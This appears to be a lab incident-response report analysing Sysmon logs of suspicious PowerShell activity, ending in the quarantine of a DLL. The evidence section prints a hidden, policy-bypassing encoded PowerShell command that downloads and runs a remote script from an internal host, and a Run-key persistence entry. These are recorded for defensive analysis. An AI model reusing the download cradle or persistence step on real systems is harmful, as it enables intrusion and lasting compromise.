# Investigation Scope
- The investigation examined Sysmon logs to identify PowerShell process execution.
- The investigation covered events recorded on December 6, 2026.
- The investigation focused on identifying and verifying unexpected PowerShell execution activity.

---

# Scenario
- The objective was to determine whether the PowerShell activity was suspicious or authorized.
- The activity was identified during a review of Sysmon logs.

---

# Investigation Methodology
- The investigation used Sysmon Event IDs 1, 11, 13, and 3 to identify and investigate PowerShell execution activity.
- Event ID 3 could not be correlated with the other events because its EventData timestamp indicated December 2, while the other relevant events were recorded on December 6. Its ProcessGuid also did not match the relevant process events.

---

# Evidence

- The logs recorded several process creation events, a registry value modification, and a file creation event involving PowerShell activity and the execution of `rundll32.exe` with `svc_update.dll`.

- The identified evidence includes:

**Event ID 1**

Image: `C:\Windows\System32\rundll32.exe`

CommandLine: `rundll32.exe "C:\Users\abdo\Downloads\svc_update.dll",0`

ParentImage: `C:\Windows\System32\cmd.exe`

ParentCommandLine: `C:\Windows\system32\cmd.exe`

---

**Event ID 1**

Image: `C:\Windows\System32\cmd.exe`

CommandLine: `C:\Windows\system32\cmd.exe`

ParentImage: `C:\Windows\System32\rundll32.exe`

ParentCommandLine: `rundll32.exe`

---

**Event ID 1**

Image: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`

CommandLine: `powershell.exe -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADIALgAxADYAOAAuADEALgA0ADoAOAA4ADgAOAAvAGkAbgBmAG8ALgBwAHMAMQAnACkA`

ParentImage: `C:\Windows\System32\cmd.exe`

ParentCommandLine: `C:\Windows\system32\cmd.exe`

---

**Event ID 11**

Image: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`

TargetFilename: `C:\Users\abdo\AppData\Local\Temp\_PSScriptPolicyTest_3jfuqkdh.bhv.ps1`

---

**Event ID 1**

Image: `C:\Windows\System32\whoami.exe`

CommandLine: `C:\Windows\System32\whoami.exe`

ParentImage: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`

ParentCommandLine: PowerShell encoded command shown above.

---

**Event ID 1**

Image: `C:\Windows\System32\HOSTNAME.EXE`

CommandLine: `C:\Windows\System32\HOSTNAME.EXE`

ParentImage: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`

ParentCommandLine: PowerShell encoded command shown above.

---

**Event ID 1**

Image: `C:\Windows\System32\ipconfig.exe`

CommandLine: `C:\Windows\System32\ipconfig.exe`

ParentImage: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`

ParentCommandLine: PowerShell encoded command shown above.

---

**Event ID 1**

Image: `C:\Windows\System32\findstr.exe`

CommandLine: `"C:\Windows\System32\findstr.exe" IPv4`

ParentImage: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`

ParentCommandLine: PowerShell encoded command shown above.

---

**Event ID 13**

RuleName: `T1060,RunKey`

EventType: `SetValue`

Image: `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`

TargetObject: `HKU\S-1-5-21-3241756-1599535966-1680581044-1000\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\LabTest`

Details: `C:\Windows\System32\calc.exe`

---

# Analysis

- The observed execution suggests a sequence of process creation events involving PowerShell, file creation, and a registry value modification.

Analyzing the recorded events in the investigation:

- Log 1 (Event ID 1): `cmd.exe` created `rundll32.exe`. The command line shows that `rundll32.exe` was launched with `svc_update.dll` as an argument.
- Log 2 (Event ID 1): `rundll32.exe` created `cmd.exe`.
- Log 3 (Event ID 1): `cmd.exe` created PowerShell with hidden execution, ExecutionPolicy Bypass, and an encoded command.
- Log 4 (Event ID 11): PowerShell created a temporary file named `_PSScriptPolicyTest_3jfuqkdh.bhv.ps1`. This may be related to PowerShell's execution policy testing.
- Log 5 (Event ID 1): PowerShell created `whoami.exe`.
- Log 6 (Event ID 1): PowerShell created `HOSTNAME.EXE`.
- Log 7 (Event ID 1): PowerShell created `ipconfig.exe`.
- Log 8 (Event ID 1): PowerShell created `findstr.exe`. Its command line contains the search string `IPv4`.
- Log 9 (Event ID 13): PowerShell set a value in the Windows Run registry key named `LabTest`, pointing to `C:\Windows\System32\calc.exe`.

- This behavior may indicate potentially suspicious PowerShell execution involving hidden execution, ExecutionPolicy Bypass, an encoded command, and an attempt to download and execute a remote script.
- The child processes suggest system and network discovery activity.
- The registry modification may indicate a persistence mechanism.
- However, the available evidence does not establish whether the downloaded script was successfully retrieved and executed, whether the registry modification was authorized, or whether `svc_update.dll` caused the subsequent PowerShell activity.

---

# Verdict

- The investigation identified suspicious PowerShell execution involving system and network discovery commands and a registry modification.
- The activity was classified as **Suspicious** based on the recorded events.
-  The available evidence supports a continuous process lineage from the initial rundll32.exe execution through cmd.exe to PowerShell and its subsequent
   child processes.
---

# Response / Containment

- The response action performed was moving `svc_update.dll` to a restricted quarantine directory and modifying its file permissions.
- The action was performed by the SOC analyst using PowerShell (Manual Quarantine).

---

# Validation / Closure

- The response was validated by checking the original and quarantine paths, comparing SHA256 hashes, and reviewing file permissions.
- The validation confirmed that the file was moved successfully without changes to its hash. However, the analyst account retained access through its membership in the Administrators group.

---

# Recommended Actions

- Review PowerShell and network logs to determine whether the downloaded script was successfully executed.
- Identify and verify the `LabTest` Run key to determine whether its creation was authorized.